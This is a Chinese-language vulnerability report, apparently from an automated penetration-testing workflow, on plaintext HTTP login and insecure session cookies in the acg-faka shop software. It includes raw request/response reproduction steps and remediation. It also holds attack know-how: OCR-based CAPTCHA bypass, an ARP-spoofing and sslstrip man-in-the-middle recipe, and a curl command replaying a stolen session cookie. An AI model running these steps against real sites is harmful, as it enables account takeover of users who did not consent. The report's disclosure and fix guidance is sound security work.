# acg-faka（异次元发卡）80 端口明文登录 + USER_SESSION 缺 Secure/HttpOnly + 跨 scheme 会话通用

## 结论
- `http://<target>/user/authentication/login` 直接 `200`，**无 Location / 无 301/302**，与 `https://` 同路径正文等长 ⇒ 同一应用、未做 HTTPS 强制。
- 登录接口 `/user/api/authentication/login` 在 80 口可用，服务端**明文接受口令**并签发会话。
- 80 口响应：`Set-Cookie: USER_SESSION=<JWT>; expires=...; Max-Age=2592000; path=/; SameSite=Lax`
  —— **无 Secure、无 HttpOnly**；443 同接口为 `path=/; secure; SameSite=Lax`。
- 该 HTTP 令牌拿去 `https://<target>/user/dashboard/index` 直接 `200` 并回显用户名/UID ⇒ **令牌跨 scheme 通用**。
- 影响面：口令与会话令牌同时出现在明文链路，中间人抓到 Cookie 即接管账号；严重度 medium（信道级，单独不构成 RCE）。
- 阴性对照：`/admin/**` 在 80 口仍是完整拦截页（1384–1386B「安全校验失败」），与 443 同页，故不存在 80 口越门面。

## 复现步骤（原始报文全部为直连，勿走系统代理）

### 1) 明文口是否直接给应用
```
GET http://<target>/user/authentication/login HTTP/1.1
Host: <target>
User-Agent: <ARTEX_UA>
```
```
HTTP/1.1 200 OK
Content-Length: 6157
title=登录 - <站点名>
（无 Location，非 301/302）
```
https 同路径同为 6157B ⇒ 同一应用，降级无损。

### 2) 验证码自动化（不是人工障碍）
```
GET http://<target>/user/captcha/image?action=login HTTP/1.1
Host: <target>
```
```
HTTP/1.1 200 OK
Content-Type: image/png
Content-Length: 1279
```
ddddocr（`DdddOcr(show_ad=False).classification(png)`）识别 = 7469。
注意：验证码一次性且绑定会话，必须与登录请求共用同一 Cookie 罐；OCR 读错会返回「验证码错误」，重取一次即可。

### 3) 明文登录，服务端直接签发令牌
```
POST http://<target>/user/api/authentication/login HTTP/1.1
Host: <target>
Content-Type: application/x-www-form-urlencoded

username=<USER>&password=<REDACTED>&captcha=7469
```
```
HTTP/1.1 200 OK
Content-Type: application/json

{"code":200,"msg":"登录成功","data":[]}

Set-Cookie: USER_SESSION=<JWT>; expires=Sat, 12-Dec-2026 06:36:02 GMT; Max-Age=2592000; path=/; SameSite=Lax
```
判据：
```
grep -oi '\bsecure\b' login80.hdr | wc -l   # → 0（443 同接口为 1）
grep -oi '\bhttponly\b' login80.hdr | wc -l # → 0
```
同时 `ACG-SHOP`、`ACG_CSP` 在 80 口也无 secure。

### 4) 跨 scheme 复用（定级关键）
```
GET https://<target>/user/dashboard/index HTTP/1.1
Host: <target>
Cookie: USER_SESSION=<第 3 步明文通道拿到的令牌>
```
```
HTTP/1.1 200 OK
Content-Length: 20951
（正文回显 <USER> / UID <uid>）
```
⇒ HTTPS 侧原样接受明文通道下发的会话，抓到一个 Cookie 即等于接管该账号会话。

### 5) 阴性对照（Admin 闸门完好）
```
http://<target>/admin/api/index              → 200 / 1385B「安全校验失败」
http://<target>/admin/authentication/login   → 200 / 1386B
http://<target>/admin/api/menu               → 200 / 1385B
http://<target>/index.php?s=/admin/api/index → 200 / 1384B
```
与 https 基线逐字节同页（仅 nonce/RequestID/随机「服务器IP」不同）；
`curl --noproxy '*' http://<源站IP>/admin/api/index -H "Host: <target>"` 亦同页 ⇒ 80 与 443 同一应用同一 Entrance 插件。

## 证伪条件
80 口对 `/user/**` 返回 301/308 指向 https；或 80 口令牌在 443 被判未登录（`Secure` 生效/Cookie 分区隔离）。

## 利用落地
同网段 ARP 欺骗 + sslstrip（bettercap `caplets/sslstrip`）或恶意热点；受害者在 `http://<target>` 登录时抓 `POST /user/api/authentication/login` 的明文 body 与响应 `Set-Cookie: USER_SESSION=...`，随后：
```
curl -sS -H "Cookie: USER_SESSION=<被抓的令牌>" https://<target>/user/dashboard/index
```
限制：信道级漏洞，需网络路径位置或诱导受害者走 http；不产生命令执行。

## 修复
1. nginx 80 口统一 `return 301 https://$host$request_uri;`
2. `USER_SESSION` / `ACG-SHOP` 补 `Secure; HttpOnly`，SameSite 按业务收紧。
3. 全站下发 `Strict-Transport-Security: max-age=31536000; includeSubDomains`。

## 落盘证据（原始报文）
`/opt/artex/data/tasks/11/i5679/`：`matrix.txt`、`p80_1..5.{hdr,body}`、`a443.{hdr,body}`、`n80.{hdr,body}`、`login80_ok.hdr`、`login80_cookies.txt`、`xscheme_https_dash.body`、`cap80_0.png`。